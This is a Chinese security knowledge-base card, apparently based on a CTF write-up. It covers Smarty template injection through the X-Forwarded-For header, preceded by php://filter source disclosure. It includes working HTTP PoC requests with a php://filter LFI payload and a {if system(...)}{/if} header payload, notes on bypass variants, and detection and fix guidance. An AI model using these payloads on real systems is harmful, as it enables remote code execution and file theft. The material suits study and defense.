---
id: web-generic-ssti-smarty-xff-display-string-header-injection
title: X-Forwarded-For 拼入 Smarty display("string:") 的头模板注入 RCE（配合 php://filter 源码泄露定位 sink）
type: scenario
domain: web
path: web/generic/ssti
technique: smarty-display-string-header-input-ssti
tags:
- ssti
- php
- smarty
- header-injection
- x-forwarded-for
- display-string
- source-disclosure
- lfi
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1020
  verified_at: '2026-12-10T02:33:47+08:00'
  notes: 已对照原文及图04-07核对：tginclude.php file=php://filter读tgxff.php源码，源码$ip取自HTTP_X_FORWARDED_FOR拼入$smarty->display("string:".$ip)，XFF注入{if system(...)}{/if}回显flag，均一致；无sources/URL；未实测PoC
url: /docs/web/generic/ssti/web-generic-ssti-smarty-xff-display-string-header-injection/
draft: false
kb_aliases:
- Smarty 头注入
- X-Forwarded-For 模板注入
- display("string:") 注入
- Smarty string resource
- tginclude php://filter
- Smarty {if system()}
---

## 一句话结论

应用把 `$_SERVER['HTTP_X_FORWARDED_FOR']`（回退 `REMOTE_ADDR`）直接拼进 `$smarty->display("string:".$ip)`，而 Smarty 的 `string:` 资源会把整段字符串当作模板源码编译；攻击者在 `X-Forwarded-For` 中注入 `{if system('cat /flag')}{/if}`，模板渲染时即执行命令。前置步骤是用 `php://filter` 读取源码定位这个 sink。

## 原理

- **Smarty string 资源**：`$smarty->display("string:<模板源码>")` 把 `string:` 之后的内容作为内联模板解析并编译成 PHP 执行，不是“输出字符串”；任何进入该参数的用户输入都是模板注入。
- **头字段参与拼接**：源码
  `$ip = isset($_SERVER['HTTP_X_FORWARDED_FOR']) ? $_SERVER['HTTP_X_FORWARDED_FOR'] : $_SERVER['REMOTE_ADDR']; echo "Ovo 你电脑的IP是："; $smarty->display("string:".$ip);`
  其中 `X-Forwarded-For` 完全由客户端控制，因此模板源码可控。
- **`{if}` 标签可调用函数**：Smarty 默认非沙箱，`{if system('cat /flag')}{/if}` 会编译成 PHP 条件表达式，`system(...)` 在渲染时执行（本题 `{if}` 内的函数直接执行并回显）。
- **前置源码泄露**：入口 `tginclude.php` 存在 `file` 参数文件包含，使用
  `php://filter/read=convert.base64-encode/resource=/var/www/html/tgxff.php`
  把 `tgxff.php` 源码以 Base64 形式包含输出，解码后即可看到上述 Smarty 拼接点，确认注入位置与参数来源。

## 触发条件

- 目标存在把请求头（`X-Forwarded-For`/`User-Agent`/`Referer` 等）拼接进 `display("string:")`、`fetch("string:")` 或 `eval` 类模板入口的代码。
- Smarty 处于默认非沙箱模式（`Security` 未启用），`{if}`/`{php}` 等标签的函数调用未被禁用。
- 能先获取/猜测到拼接该头的源码或通过 LFI/源码泄露确认 sink（本题用 `php://filter`）。

## 利用步骤

1. 用 `php://filter` 读取可疑包含页面源码，定位 `$smarty->display("string:".$ip)` 与 `$ip` 来源头。
2. 在请求中设置 `X-Forwarded-For: {if system('cat /flag')}{/if}`（按目标路径调整命令）。
3. 请求同一页面；Smarty 将头内容作为模板编译，`{if}` 中 `system()` 执行并回显命令输出。

## PoC

```http
POST /tginclude.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

file=php://filter/read=convert.base64-encode/resource=/var/www/html/tgxff.php
```

```http
GET /tgxff.php HTTP/1.1
Host: target
X-Forwarded-For: {if system('cat /tgffff11laaaggggg')}{/if}
```

## 变体与关联

- 变体：注入头可换成 `User-Agent`、`Referer`、`Client-IP` 等任何被拼进模板的头；sink 也可为 `fetch("string:".$x)`、`display('eval:'.$x)` 等。
- 变体：若 Smarty 开启 Security 或禁用函数，可改用 Smarty 4/5 静态方法绕过等手法（见关联卡）。
- 关联：[[web-generic-ssti-smarty-direct-rce-v4-v5-bypass]]（Smarty SSTI 的通用直接 RCE 与版本绕过，sink 相同、入口不同）；[[web-generic-ssti-otcms-admin-template-smarty-rce]]（后台模板编辑入口）。
- 关联：`php://filter` 源码读取用于定位 sink 的通用思路亦见于文件包含类场景卡。

## 检测与防御

- 检测：请求头中出现 `{`、`}`、`{if`、`{php`、`system(`、`cat ` 等模板/命令特征；同一 IP 先出现 `php://filter` 包含请求、随后带头部 payload 的请求。
- 检测：WAF 对 `X-Forwarded-For` 等头做模板标签与危险函数匹配。
- 修复：禁止用户输入进入 `display("string:")`；对头值做严格白名单（IP 格式）并转义；开启 Smarty Security 策略、禁用危险函数与 `{php}` 标签。
- 加固：文件包含参数白名单化，禁止 `php://filter` 等伪协议；模板目录之外的文件不可包含。
